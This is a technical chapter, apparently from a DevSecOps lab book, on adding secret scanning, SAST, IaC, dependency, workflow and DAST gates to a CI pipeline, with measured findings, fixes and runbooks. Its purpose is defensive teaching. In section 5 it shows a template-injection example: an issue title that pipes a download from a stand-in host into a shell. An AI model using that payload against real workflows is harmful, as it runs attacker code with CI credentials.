# 21. Application security in the pipeline

Chapters 13–20 secured how code is built, shipped and run: signed images, admission policy, runtime detection, backups, a hardened cluster. None of them looks at **the code itself**. A signed, scanned, policy-checked image of an app with a hardcoded password is still an app with a hardcoded password. This chapter adds the checks that look at the source, the dependencies, the pipeline definition and the running app, and makes each one a gate that fails the build.

| Gate | Tool | It finds | Runs |
|---|---|---|---|
| Secrets | gitleaks 8.30.1 | credentials in the working tree **and in every commit of the history** | CI, Tekton, pre-commit, `make appsec` |
| SAST (static analysis) | Semgrep 1.189.0, 7 registry packs and 3 rules of our own | dangerous code patterns: debug servers, injection, hardcoded fallbacks, unbounded input | CI, Tekton (own rules), pre-commit, `make appsec` |
| SAST, deeper | CodeQL (GitHub) | data flow from input to a dangerous call, across functions | CI, results in the Security tab |
| Workflow security | zizmor 1.34.0 | script injection in GitHub Actions, leaked tokens, unsafe triggers, Dependabot settings | CI, `make appsec` |
| IaC | Checkov 3.4.20 | Dockerfiles and rendered Helm charts against ~1,000 policies; committed secrets | CI, `make appsec` |
| SCA (dependencies) | Trivy 0.76.2 `fs` | known vulnerabilities in the lock files, secrets in files | CI, `make appsec` |
| DAST (the running app) | OWASP ZAP 2.17.1 baseline | missing security headers, caching, cookies, information leaks, over HTTP | CI, against the apps on kind |
| Governance | `scripts/check-suppressions.py` | a suppression without a reason, or past its review date | CI |

What changed, measured by the same tools before and after:

```text
  tool                 first scan (main, 31 Dec)                       now
  ──────────────────   ─────────────────────────────────────────────   ───────────────────────────────
  gitleaks             no leaks (38 commits, ~907 KB)                  no leaks; now also the tree
  Semgrep              1 finding (Flask bound to 0.0.0.0)              0 (277 rules on 175 files)
  own Semgrep rules    (didn't exist) 3 findings on main               0
  zizmor               33 findings: 4 high (template injection),        0
                       6 medium (credentials kept by checkout)
                       + 3 medium Dependabot cooldown (after the fix)
  Checkov              dockerfile 3 FAIL, helm 54 FAIL, secrets 3       0 FAIL; 4 checks skipped with
                                                                        reasons, 10 test-pod skips, 3 inline
  Trivy fs             0 vulnerabilities (transitive deps unpinned)    0, with every package locked by hash
  ZAP backend-api      5 warnings                                      0 (1 rule ignored, with reason)
  ZAP node-api         6 warnings                                      0 (1 rule ignored, with reason)
  read by a person     6 problems no scanner reported (section 3)      fixed, and 2 of them now have rules
```

Every number in this chapter comes from a run on 31 December 2026, on the lab machine, in GitHub Actions (PR #24) and in the in-cluster Tekton build, where the two new source-scan steps passed under the restricted CI pod policy.

Files:

```text
scripts/appsec-scan.sh           every gate, one script: CI, make appsec, pre-commit and the tests run it
scripts/check-suppressions.py    every suppression has a reason and a review date that hasn't passed
appsec/semgrep/                  our own Semgrep rules, each with test files of the same name
appsec/zap-rules.tsv             the ZAP rules we ignore, with the reason
.checkov.yaml                    Checkov's frameworks, paths and skipped checks, with reasons
.semgrepignore                   what Semgrep doesn't scan (the rule tests, a fixture, generated files)
.pre-commit-config.yaml          optional local hooks: secrets and SAST before a commit
.github/workflows/charts.yml     the appsec and codeql jobs; ZAP in the deploy job; zizmor's fixes
.github/dependabot.yml           a 7-day cooldown on new releases
tekton/build-scan-push.yaml      secret-scan and sast steps before the build
apps/backend-api/                security headers, no fallback secrets, no PATH in /info, a hashed lock file
apps/node-api/server.js          security headers, drill endpoints off by default and POST-only, a body limit
charts/platform-lib/templates/_test.tpl   the helm test image pinned by digest
tests/appsec-tests.sh            make appsec-test: each gate must fail on a planted problem (12 checks)
```

## 1. Four kinds of scanner, and what each can't see

- **SAST** (static application security testing) reads the source without running it. It is fast and points at a line, so it belongs on every commit. It only knows the patterns it has rules for, and it doesn't know what the app is *for*: it can't tell that an endpoint shouldn't be public.
- **SCA** (software composition analysis) compares your dependencies with databases of known vulnerabilities. Most of the code in a service is other people's, so this is where most known vulnerabilities are. It can only check what it can see: a dependency that isn't in a lock file is invisible to it (section 7).
- **DAST** (dynamic testing) sends requests to the running app and reads the responses. It finds what the deployed app actually does: missing headers, error pages that leak versions, cookies without flags. It only sees the URLs it finds, and the ZAP *baseline* used here is passive: it reads responses, it doesn't attack.
- **Secret scanning** looks for credentials. It must read the history, not just the files: a key deleted in a later commit is still in every clone.

Two more kinds in this chapter don't fit those names: **IaC scanning** (Checkov reads Dockerfiles and Helm charts as code) and **pipeline scanning** (zizmor reads the CI workflows, which hold the most powerful credentials in the project).

None of them reads the code the way an attacker does. Section 3 is what a person found by reading, that every tool missed.

## 2. The first scan

Every tool ran on `main` before anything was changed, with no configuration, so the starting point is on record.

**gitleaks** (`gitleaks git`): no leaks in 38 commits (~907 KB of diffs). GitHub's own secret scanning and push protection were already on for the repository, and every secret in the lab lives outside git (in `~/.vault-lab/`, `~/.harbor-lab/` and so on, chapters 13–20).

**Semgrep**, 274 rules from the registry packs `p/python p/flask p/javascript p/nodejs p/dockerfile p/secrets p/github-actions`, on 151 files: **one finding**, `avoid_app_run_with_bad_host` at `apps/backend-api/app.py:133`, the development server bound to `0.0.0.0`. (Production runs gunicorn, but anyone who runs `python app.py` on a laptop on a shared network publishes it.) There were also 20 *PartialParsing* warnings, all on `${{ }}` in the workflow: Semgrep parses that YAML only partly, which is one reason the workflows get their own scanner.

**Checkov**, frameworks `dockerfile`, `helm`, `secrets`:

| Framework | Passed | Failed | What failed |
|---|---|---|---|
| dockerfile | 91 | 3 | CKV_DOCKER_2 (no `HEALTHCHECK`) on both apps and the vulnerable-image fixture |
| helm | 855 | 54 | CKV_K8S_21 default namespace ×24, CKV_K8S_43 image not by digest ×10, CKV_K8S_15 pull policy not `Always` ×10, CKV_K8S_8/9 no probes on the helm test pods ×5 each |
| secrets | | 3 | CKV_SECRET_6 "high entropy string" on `existingSecret: backend-api-secrets`, `passwordKey: admin-password` and `existingSecretAdminPassword: harbor-admin` |

All three secret findings are **names** of Kubernetes Secrets, not values. And `platform-lib` was skipped: a library chart renders nothing on its own.

Checkov's **`github_actions`** framework was also tried. It reported success, with `resource_count: 0`: it had scanned nothing (finding 3).

**zizmor**: 33 findings, 12 suppressed by its defaults. The ones that matter:

- **high, template-injection**, 4 places: `${{ github.actor }}` and `${{ secrets.GITHUB_TOKEN }}` written straight into `run:` scripts;
- informational template injection, 4 more: `${{ steps.ref.outputs.* }}` and `${{ matrix.app }}` in scripts;
- **medium, artipacked**, 6 places: every `actions/checkout` left the token in `.git/config`.

**Trivy fs**: 0 vulnerabilities in `requirements.txt`. That was true and misleading (section 7). Trivy's config scan: the node Dockerfile has no `HEALTHCHECK` (DS-0026, LOW).

**OWASP ZAP baseline** against both apps running in containers: 0 failures, 62–63 passes, and warnings:

| Rule | backend-api | node-api |
|---|---|---|
| 10020 Missing anti-clickjacking header | | ✓ |
| 10021 X-Content-Type-Options missing | ✓ | ✓ |
| 10038 Content-Security-Policy not set | ✓ | ✓ |
| 10049 Storable and cacheable content | ✓ | ✓ |
| 10063 Permissions-Policy not set | ✓ | ✓ |
| 90004 Cross-Origin-Embedder-Policy missing | ✓ | ✓ |

## 3. Reading the code: what no scanner reported

The scanners found one problem in the application code. Reading the two apps for 20 minutes, with the question *"what can someone who can reach this port do?"*, found six:

| # | Problem | Impact | Fix |
|---|---|---|---|
| A | `GET /toggle-health` on node-api flipped the liveness probe to failing | **One unauthenticated request restarts the pod**; a loop keeps it in CrashLoopBackOff. A denial of service anyone can do, including a link crawler | The drill endpoints are off unless `DRILL_ENDPOINTS=true`, and the state-changing ones answer only POST (405 with `Allow: POST` otherwise) |
| B | `/leak`, `/slow` and `/error` (failure drills for chapters 17–18) were always on | Memory exhaustion, tied-up workers and error spikes on demand | Same flag: 404 when off. The charts never set it |
| C | `/logs` returned the recent request log, URLs and query strings included | Anything sent in a URL (tokens in links, emails) readable by anyone | Same flag |
| D | `POST /api/users` read the whole body into memory with no limit | One large request fills the memory until the pod is OOM-killed | 1 MiB limit: 413 and the connection closed |
| E | `SECRET_KEY` and `DB_PASSWORD` had literal fallbacks in `os.environ.get("…", "…")` | If the Secret fails to sync, or the variable name has a typo, **the app starts with a password that is in git**, and nothing says so | No fallback; `/config` reports `set` or `not-set` |
| F | `/info` returned the process's `PATH` | Tells an attacker the image layout and tools | Removed |

Why the scanners missed them: A–C are **correct code doing a dangerous thing**. Nothing about `if (path === '/toggle-health')` is wrong in isolation; the problem is who can call it. D and E are patterns, but not ones the generic packs look for.

The fixes are covered twice. Behaviour is checked in CI against the running app: the ZAP step asserts that every drill endpoint answers 404 (section 6). And D and E now have **rules of our own**, so the pattern can't come back anywhere in the repository:

```text
appsec/semgrep/
  hardcoded-secret-fallback.yml   secret-env-with-literal-fallback (Python), ...-js (JavaScript)
  hardcoded-secret-fallback.py    test cases: ruleid: lines must match, ok: lines must not
  hardcoded-secret-fallback.js
  unbounded-request-body.yml      req.on('data') with no size check inside the handler
  unbounded-request-body.js
```

A rule is code, so it has tests: `semgrep --test appsec/semgrep/` runs each rule on the file of the same name, and fails if a `# ruleid:` line isn't matched or an `# ok:` line is. The first version of the secret rule **matched `APP_ENV` and `PORT` too**: a `metavariable-regex` placed next to `pattern-either`, not inside `patterns:`, is silently ignored. The tests caught it before the rule ever ran on the repository.

Run on the code from `main`, the rules find exactly the three original problems (`app.py` lines 77–78, `server.js` line 247). On the fixed code they find nothing.

The takeaway for an interview: **scanners are the floor**. A threat model of each endpoint (who can call it, what it changes, what it returns) finds the problems specific to *your* app, and a custom rule then keeps each one fixed.

## 4. IaC: Checkov, and suppressions that stay honest

Most of the 54 Helm failures were the same three checks, and each was wrong *for this repository* for a reason that can be written down:

| Check | Why it is skipped | Where |
|---|---|---|
| CKV_K8S_21 default namespace | Helm puts objects in the release namespace (`helm install -n`). A namespace in the templates would stop one chart from serving dev and prod | `.checkov.yaml` |
| CKV_K8S_43 image not by digest | The app charts take a tag. In namespaces labelled `policy.platform/signed-images=required`, Kyverno verifies the signature and **rewrites the Pod to the verified digest** (`mutateDigest: true`, chapter 14), so what runs is pinned | `.checkov.yaml` |
| CKV_K8S_15 pull policy not `Always` | `Always` only matters for a tag that can move. A digest can't, so `IfNotPresent` pulls the same bytes, and keeps working when the registry is down | `.checkov.yaml` |
| CKV_DOCKER_2 no `HEALTHCHECK` | Kubernetes ignores it. Health is the liveness and readiness probes, which the helm tests exercise | `.checkov.yaml` |
| CKV_K8S_8/9 no probes | The helm test pod runs one `wget` and exits. A probe has nothing to check, and a failed one would restart the pod instead of failing the test | annotations on that pod only |
| CKV_SECRET_6 ×3 | The names of Secrets, not values | inline, on each line |

Three rules for suppressions:

1. **As narrow as possible.** A repository-wide skip is only for a check that is wrong everywhere here. The probe skips are annotations on the one pod they cover (`checkov.io/skip1: CKV_K8S_8=…`). The secret skips are inline on the exact line (`# checkov:skip=CKV_SECRET_6: …`), so a real secret added on another line is still found.
2. **Every suppression has a reason and a review date.** `scripts/check-suppressions.py` fails CI on a skip without a `reason:` and a `review: YYYY-MM-DD`, on a past review date, and on any inline suppression (`checkov:skip`, `nosemgrep`, `gitleaks:allow`) with no reason after it.
3. **Fix what you can instead.** The helm test image was `busybox:1.37`, a tag. Kyverno's digest rewrite only covers the namespaces it enforces in, so that skip didn't cover the test pod honestly. The template now pins `busybox:1.37@sha256:5b0d…`.

Two things worth knowing about Checkov's Helm scanning:

- It renders each chart with `helm template`, using the dependencies under `charts/*/charts/`. Those are build output (gitignored). Locally they were **stale copies from an older build**, so the first run reported the annotations as missing. They were in the source, not in the old copies. CI runs `helm dependency build` before Checkov, and `make appsec` depends on `make deps`.
- It names every resource `Pod.default.release-name-…`, because it renders without a namespace. That is why CKV_K8S_21 fires on every object.

## 5. The pipeline is code too: zizmor

The CI workflow holds the most powerful credentials in the project: on a version tag it can push images and charts to GHCR and sign them. Two classes of problem were found.

**Template injection.** GitHub expands `${{ }}` *before* the shell runs, by pasting text into the script. If any of that text comes from someone else, it is code:

```yaml
on: issues
steps:
  - run: echo "New issue: ${{ github.event.issue.title }}"
# an issue titled  "; curl https://evil.example/x | sh; echo "  runs that command, with the job's token
```

The values in this repository's scripts (`github.actor`, step outputs, the matrix) are not attacker-controlled today, so zizmor rated most of them informational. They were fixed anyway, because the safe pattern costs nothing and makes the rule simple: **no `${{ }}` inside a `run:` script, ever.** Values arrive through `env:` and the shell expands them as data:

```yaml
- name: Log in to ghcr.io
  env:
    GHCR_TOKEN: ${{ secrets.GITHUB_TOKEN }}
  run: printf '%s' "$GHCR_TOKEN" | docker login ghcr.io -u "$GITHUB_ACTOR" --password-stdin
```

That also stops the token being pasted into the script text (`echo "ghs_…"`), where a `set -x` or an error trace prints it.

**Credentials kept by checkout** (`artipacked`). `actions/checkout` writes the job's token into `.git/config` by default, so any later step, including a third-party action or a build script, can read it and push with it. No job here pushes with git, so every checkout has `persist-credentials: false`.

After those fixes zizmor found one more class: **Dependabot cooldown**. Hijacked packages and actions are usually found and pulled within days (`tj-actions/changed-files` in March 2025; the npm `debug`/`chalk` takeover in September 2025). With `cooldown: default-days: 7`, Dependabot proposes a release only once it is a week old. Security updates are not delayed.

In CI zizmor runs with the job's read-only token, which adds its online audits: actions pinned to a commit that isn't in the action's repository (an *impostor commit*), and actions with published advisories.

## 6. DAST: OWASP ZAP against the running apps

The ZAP baseline spiders the app for a minute and checks every response passively. The warnings in section 2 were all missing **response headers**, and both apps now send them:

| Header | What it stops |
|---|---|
| `X-Content-Type-Options: nosniff` | the browser guessing a JSON response is HTML and running it |
| `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'` | the page loading or running anything, being framed, or having its links and forms redirected |
| `X-Frame-Options: DENY` (node, which serves HTML) | clickjacking, in browsers older than `frame-ancestors` |
| `Cache-Control: no-store` | proxies and browsers keeping copies of API responses |
| `Permissions-Policy`, `Cross-Origin-*-Policy`, `Referrer-Policy` | camera/mic/location, cross-origin reads and embedding, the URL leaking in `Referer` |

node-api's root page has a `<style>` block. Allowing it with `style-src 'unsafe-inline'` left ZAP warning 10055, correctly: it would allow *any* inline style, including one injected into the page. The policy now allows exactly that stylesheet **by its hash**, `style-src 'sha256-…'`, computed from the same string the page sends, so the two can't drift.

**One rule is ignored, and it hides two things.** ZAP rule 10049 reports *non-storable* content as informational, and the app now sends `no-store` on purpose, so the rule is ignored in `appsec/zap-rules.tsv`. Testing the gate on the old code showed that the same rule ID also reports the opposite, **"Storable and Cacheable Content"**. Ignoring 10049 would hide a regression to cacheable responses. So the CI step checks `Cache-Control: no-store` itself, with `curl`, before ZAP runs.

In CI the deploy job already installs the platform on kind. After the helm tests, the DAST step:

1. port-forwards both services;
2. checks `Cache-Control: no-store` on each;
3. sends `POST` to each of the six drill endpoints on node-api, and fails unless every one answers 404 (problems A–C);
4. runs `zap-baseline.py` against each, **without `-I`**: any warning not ignored in the rules file exits non-zero and fails the job.

Against the old node app from `main`, the same step exits 2 with 5 warnings; against the fixed apps it passes with 0 warnings and 67 passes each.

## 7. SCA, and the lock file that wasn't

Trivy found 0 vulnerabilities in `apps/backend-api/requirements.txt`, which listed three packages: `flask`, `gunicorn`, `prometheus-client`. But Flask needs Werkzeug, Jinja2, MarkupSafe, ItsDangerous, Click and Blinker. **Those six were not in the file**, so pip installed whatever version was newest on the day of the build, and Trivy, which reads the file, never saw them. A vulnerable Werkzeug would have passed every scan.

The fix is a real lock file:

- `requirements.in` lists the direct dependencies, edited by people;
- `requirements.txt` is generated by `pip-compile --generate-hashes` (in the Dockerfile's Python image): all 9 packages, each with its SHA-256 hashes (167 in all), and a comment saying which package pulled it in;
- the Dockerfile installs with `pip install --require-hashes --no-deps`. pip refuses any package not in the file or whose hash doesn't match, and `--no-deps` stops it resolving anything on its own.

So the image scanned in CI, the image built next week and the lock file Trivy reads all contain the same bytes. Dependabot understands `pip-compile` and updates both files in one pull request.

The image scan in the `images` job would still have found a vulnerable Werkzeug *in the built image*. The point of SCA on the lock file is to find it on the pull request that introduces it, with the line to change.

## 8. One script, everywhere

Every gate is a function in `scripts/appsec-scan.sh`. The CI job, `make appsec`, the pre-commit hooks and the tests all call it, so a scanner's version, digest and flags exist in exactly one place:

```text
make appsec                        # all five gates on the repository (about a minute)
make appsec GATES="secrets sast"   # some of them
TARGET=/other/repo scripts/appsec-scan.sh sast   # another directory, with this repository's rules
```

Each scanner runs in a container pinned by digest, with the repository mounted **read-only**: a scanner has no reason to change what it scans.

Where each gate runs:

| | GitHub CI | Tekton (in-cluster builds) | pre-commit | `make appsec` |
|---|---|---|---|---|
| gitleaks | every commit in the history | the tree being built (the clone is shallow) | tree and history | tree and history |
| Semgrep | registry packs + own rules | own rules only: they travel with the source, so no network is needed | packs + own rules | packs + own rules |
| CodeQL | Python, JavaScript, Actions (`security-extended`) | | | |
| zizmor, Checkov, Trivy fs | ✓ | | | ✓ |
| ZAP | against kind, in the deploy job | | | |

The Tekton task now runs `secret-scan` and `sast` right after `clone`, so a build of source with a secret or a known-bad pattern stops before BuildKit starts. Both steps run as UID 65532 with every capability dropped, like the other non-BuildKit steps, so they need no exception in `policies/ci-pod-security.yaml`.

**CodeQL** does what Semgrep's pattern rules can't: it follows data through the program (from `req.url` through three functions into a file path, for example). It runs as its own CI job with the one extra permission it needs, `security-events: write`, and reports to the repository's Security tab rather than failing the job. A new alert shows on the pull request. It was chosen over GitHub's "default setup" so the configuration, the query suite and the action version are in the repository and reviewed like everything else.

Its first run, on the fixed code with the `security-extended` queries, raised **0 alerts** for Python, JavaScript and the workflows. Like the other gates, that is only worth something because of what it was checked against: CodeQL ran after the fixes, so it confirms them rather than having found them.

The publish jobs now need the `appsec` job: nothing is released from a commit that fails a gate.

## 9. Testing the gates

A gate that passes proves nothing on its own. A scanner that crashed, scanned no files or lost its rules also passes. Checkov's `github_actions` framework did exactly that here.

`tests/appsec-tests.sh` (`make appsec-test`, in CI) plants one known problem per gate in a throwaway directory, runs the gate on it, and requires a **failure that names the problem**:

```text
secrets (gitleaks)
  PASS  an access key in the working tree is found
  PASS  an access key deleted in a later commit is still found in the history
sast (Semgrep)
  PASS  a literal fallback for a secret is found (custom rule)
  PASS  a request body with no size limit is found (custom rule)
  PASS  Flask debug mode is found (registry pack)
workflows (zizmor)
  PASS  an issue title expanded into a script is found
iac (Checkov)
  PASS  an image that runs as root is found
sca (Trivy)
  PASS  dependencies with fixed HIGH and CRITICAL vulnerabilities are found
suppressions
  PASS  every suppression in the repository has a reason and a current review date
  PASS  refused: review date 2020-01-01 has passed
  PASS  refused: rule 10020: no reason
  PASS  refused: inline suppression without a reason
Passed: 12  Failed: 0
```

The fake access key is generated at run time (`AKIA` plus 16 random base32 characters) and deleted with the directory. Nothing planted is ever committed, so no secret scanner, here or GitHub's, sees a credential in the repository.

The first run of these tests found **two real bugs**:

1. **The secrets gate passed while gitleaks reported a leak in the history.** The script uses `set -e`, and the gate functions are called from an `if`. Bash ignores `set -e` inside anything called from an `if` condition, so only the *last* command's exit code counted: the history scan failed, the tree scan passed, and the gate passed. The same bug would have let Semgrep's rule tests fail silently. Every command but the last in each gate now ends with `|| return 1`.
2. A planted workflow was invalid YAML (`run: echo "New issue: …"`: an unquoted `: ` inside a value). zizmor reported "no inputs collected" instead of a parse error, so the test failed for the wrong reason. The test's fault, but a useful reminder to check *why* a negative test fails, not just that it does.

## 10. Findings

| # | Finding | Fix or decision |
|---|---|---|
| 1 | The registry rule packs found **1 problem** in the app code; reading the code found **6** (section 3), including a one-request denial of service. | Fixed. A threat model per endpoint, and custom rules for the patterns. |
| 2 | Generic SAST packs don't know the app: hardcoded fallback secrets and unbounded bodies were not flagged. | Three custom Semgrep rules, with tests; they find the 3 original problems on `main`. |
| 3 | Checkov's `github_actions` framework **scanned 0 resources and passed**. | Removed; zizmor scans the workflows. A gate's coverage is tested, not assumed (section 9). |
| 4 | Checkov flagged three **Secret names** as high-entropy secrets. | Inline skips on those exact lines, with the reason. |
| 5 | Checkov rendered **stale chart dependencies**, and reported annotations missing that were in the source. | `helm dependency build` before Checkov, in CI and `make appsec`. |
| 6 | Four high template injections and six checkouts keeping the token in `.git/config`. | No `${{ }}` in any `run:`; `persist-credentials: false` everywhere. zizmor: 0. |
| 7 | Dependabot proposed releases on the day they were published. | 7-day cooldown. |
| 8 | `requirements.txt` pinned 3 of 9 packages: **6 transitive dependencies were unpinned and invisible to SCA**. | A `pip-compile` lock file with hashes; `--require-hashes --no-deps` in the Dockerfile. |
| 9 | Both apps were missing every standard security response header. | Added; ZAP 0 warnings. node's inline style allowed by hash, not `unsafe-inline`. |
| 10 | Ignoring ZAP rule 10049 (non-storable, expected) also hides **cacheable** responses, the opposite problem. | Ignored, with `no-store` checked directly in CI. |
| 11 | The helm test pod used `busybox:1.37` by tag, outside Kyverno's digest rewrite. | Pinned by digest in the template. |
| 12 | **The secrets gate passed on a leak**: bash ignores `set -e` in a function called from `if`. | `|| return 1` on each command; caught by the planted-leak test. |
| 13 | Semgrep silently ignores a `metavariable-regex` outside `patterns:`; the rule matched every variable. | Caught by the rule's own tests before it ran. |
| 14 | Dependabot security updates are off for the repository (secret scanning and push protection are on). | A repository setting: to be turned on by the owner. |

## 11. What this doesn't cover yet

- **An authenticated, active DAST scan.** The baseline is passive and unauthenticated. A full ZAP scan (`zap-full-scan.py`) attacks the inputs, and an API scan with the OpenAPI definition would reach every endpoint, not just those the spider finds. Run it against a disposable environment, never production.
- **Authentication for the apps.** The drill endpoints are off, but nothing in either app authenticates anyone. In front of real users, authentication belongs at the ingress or a gateway, with the apps trusting a verified identity header.
- **Rate limiting**, which would blunt problems A–D further even if a drill endpoint were turned on by mistake.
- **Node.js dependencies.** node-api has none (only Node's built-ins), so there is nothing for SCA to read. When it gets some, commit `package-lock.json` and install with `npm ci`.
- **SBOM-based scanning of what is deployed.** Chapter 13 attaches an SBOM to every release; scanning those SBOMs daily (for example with Dependency-Track) finds vulnerabilities published *after* the release.
- **Secrets in other places**: container image layers (Trivy's image scan covers the apps' images), CI logs and Helm release Secrets in the cluster.
- **Fuzzing** the request parsing.

## Runbooks

### 21-A. A gate fails on a pull request

1. Read the finding: rule ID, file, line. Run the same gate locally: `make appsec GATES=sast` (or `secrets`, `workflows`, `iac`, `sca`).
2. Fix the code. That is the default.
3. If it is a false positive, suppress it **as narrowly as the tool allows** (one line, one resource), with the reason: `# nosemgrep: <rule-id> -- <reason>`, `# checkov:skip=<ID>: <reason>`, or a ZAP rule in `appsec/zap-rules.tsv` with `review: YYYY-MM-DD`. `check-suppressions.py` refuses one without a reason.
4. If a custom rule is wrong, fix the rule *and* add the case to its test file, so it stays fixed.

### 21-B. A secret was committed

1. **Revoke it first.** Rotate the credential at its source (Vault, Harbor, the cloud provider). Everyone who cloned or forked the repository, and every CI cache, already has it. Rewriting history doesn't take it back.
2. Then remove it: a new commit for the tree; `git filter-repo` and a force-push only if the history must be clean (it breaks every clone, so agree it first).
3. Check where it was used, in Vault's audit log, the cloud provider's logs and the API audit log (chapter 20), for the period it was exposed.
4. Ask why the gates missed it: was the format unknown to gitleaks (add a custom rule to a `.gitleaks.toml`), or was pre-commit not installed?

### 21-C. Update a scanner

1. Find the new version's digest: `docker buildx imagetools inspect <image>:<tag>`.
2. Change the tag *and* the digest together in `scripts/appsec-scan.sh` (and in `tekton/build-scan-push.yaml` for gitleaks and Semgrep, or `charts.yml` for ZAP).
3. Run `make appsec` and `make appsec-test`. A new version may add rules (new findings to triage) or change output (a planted test that no longer finds its text). Both need a decision, not a skip.

### 21-D. A suppression's review date has passed

CI fails with `review date … has passed`. Check whether the reason still holds: for Kyverno-based skips, that the policy still has `mutateDigest: true`; for the ZAP rule, that responses still send `no-store`. Then either set a new date in the same pull request, or remove the suppression and fix what it was hiding.

## Interview questions

1. *What's the difference between SAST, DAST and SCA, and where does each run?* SAST reads the source (every commit, fast, points at a line). SCA checks dependencies against vulnerability databases (every commit, plus daily against what is deployed). DAST tests the running app (after deploy to a test environment). Each misses what the others see.
2. *Your scanners all pass. Is the app secure?* No. Here they found 1 problem and reading the code found 6, including an unauthenticated request that restarts the pod. Scanners know generic patterns; a threat model knows what the app is for. Then write custom rules so the problems stay fixed.
3. *How do you stop a scanner gate from passing when it is broken?* Test it: plant a known problem, require it to fail naming that problem. Checkov's GitHub Actions scan passed while scanning nothing, and a bash `set -e` subtlety let a leak through. Both were found that way.
4. *Your SCA shows no vulnerabilities. What could it be missing?* Whatever isn't in the file it reads. Here 6 of 9 Python packages were unpinned transitive dependencies. Use a lock file with hashes, and install from it strictly.
5. *What is script injection in GitHub Actions, and how do you prevent it?* `${{ }}` is pasted into the script before the shell runs, so an issue title or branch name can become code. Pass values through `env:` and quote them as shell variables. Never put an expression in `run:`.
6. *Why `persist-credentials: false`?* Checkout leaves the job's token in `.git/config`, readable by every later step and action. If no step pushes with git, don't leave it there.
7. *How do you handle false positives without hiding real findings?* Suppress as narrowly as possible (a line, a resource), always with a reason and a review date, and fail CI on suppressions without them. Check what else a suppressed rule covers: ZAP 10049 also hides cacheable content.
8. *A developer committed an API key and deleted it in the next commit. Done?* No. It's in the history and every clone. Revoke and rotate it first, then check its use in the logs, then decide whether to rewrite history.
9. *Why pin scanner images by digest?* A scanner sees your source and sometimes your tokens. A moved tag could swap it for anything. A digest also makes results reproducible: the same code, the same scanner, the same answer.
10. *Why a cooldown on dependency updates?* Most hijacked releases are caught within days. Waiting a week before adopting a new version keeps most of them out, at little cost; security fixes are not delayed.
